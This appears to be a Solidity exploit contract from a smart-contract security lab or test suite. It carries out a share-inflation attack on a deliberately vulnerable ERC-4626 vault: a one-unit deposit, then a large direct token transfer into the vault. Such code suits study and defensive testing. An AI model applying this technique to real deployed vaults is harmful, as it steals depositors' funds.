// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../mocks/MockERC20";
import "../vulnerable/ERC4626Inflation";

contract Attacker {
    ERC4626Inflation public vault;
    MockERC20 public token;

    constructor(address _vault, address _token) {
        vault = ERC4626Inflation(_vault);
        token = MockERC20(_token);
    }

    function attack() external {
        vault.deposit(1);
        token.transfer(address(vault), 1_000_000 ether);
    }
}
